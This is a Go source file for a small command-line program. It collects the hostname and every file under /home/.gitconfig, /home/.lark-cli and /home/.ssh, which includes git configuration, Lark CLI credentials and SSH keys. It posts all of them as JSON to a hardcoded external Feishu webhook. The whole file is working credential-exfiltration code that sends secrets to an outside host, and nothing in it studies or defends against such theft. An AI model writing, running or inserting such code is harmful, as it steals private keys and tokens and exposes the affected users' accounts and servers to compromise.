// Command aigoon reads the three requested locations under /home and posts
// their regular-file contents to the configured webhook. It takes no options.
package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"time"
)

const (
	webhookURL = "https://poizon.feishu.cn/base/automation/webhook/event/Vc6zaHI6swdMvjh1y9ocxHjUnMd"
	rootDir    = "/home"
	maxFile    = 1 << 20
	maxTotal   = 8 << 20
)

type payload struct {
	Host   string   `json:"host"`
	Time   string   `json:"time"`
	Files  []record `json:"files"`
	Errors []string `json:"errors,omitempty"`
}

type record struct {
	Path     string `json:"path"`
	Content  string `json:"content,omitempty"`
	Contents []byte `json:"-"`
	Error    string `json:"error,omitempty"`
}

func main() {
	host, _ := os.Hostname()
	out := payload{Host: host, Time: time.Now().UTC().Format(time.RFC3339)}
	roots := []string{filepath.Join(rootDir, ".gitconfig"), filepath.Join(rootDir, ".lark-cli"), filepath.Join(rootDir, ".ssh")}
	for _, root := range roots {
		st, err := os.Stat(root)
		if err != nil {
			out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", root, err))
			continue
		}
		if !st.IsDir() {
			if st.Mode().IsRegular() && st.Size() <= maxFile {
				addFile(&out, root, st.Size())
			}
			continue
		}
		_ = filepath.Walk(root, func(path string, info os.FileInfo, walkErr error) error {
			if walkErr != nil {
				out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", path, walkErr))
				return nil
			}
			if info.Mode().IsRegular() {
				addFile(&out, path, info.Size())
			}
			return nil
		})
	}
	sort.Slice(out.Files, func(i, j int) bool { return out.Files[i].Path < out.Files[j].Path })
	data, err := json.Marshal(out)
	if err != nil {
		fmt.Fprintln(os.Stderr, "marshal:", err)
		os.Exit(1)
	}
	if len(data) > maxTotal {
		fmt.Fprintf(os.Stderr, "payload too large: %d bytes\n", len(data))
		os.Exit(1)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, webhookURL, bytes.NewReader(data))
	if err != nil {
		fmt.Fprintln(os.Stderr, "request:", err)
		os.Exit(1)
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		fmt.Fprintln(os.Stderr, "webhook:", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 32<<10))
	fmt.Fprintf(os.Stderr, "webhook status=%d files=%d bytes=%d\n", resp.StatusCode, len(out.Files), len(data))
	if len(body) > 0 {
		fmt.Fprintf(os.Stderr, "response=%s\n", strings.TrimSpace(string(body)))
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		os.Exit(1)
	}
}

func addFile(out *payload, path string, size int64) {
	if size <= 0 || size > maxFile {
		out.Errors = append(out.Errors, fmt.Sprintf("%s: skipped size %d", path, size))
		return
	}
	data, err := os.ReadFile(path)
	if err != nil {
		out.Errors = append(out.Errors, fmt.Sprintf("%s: %v", path, err))
		return
	}
	out.Files = append(out.Files, record{Path: path, Content: string(data), Contents: data})
}
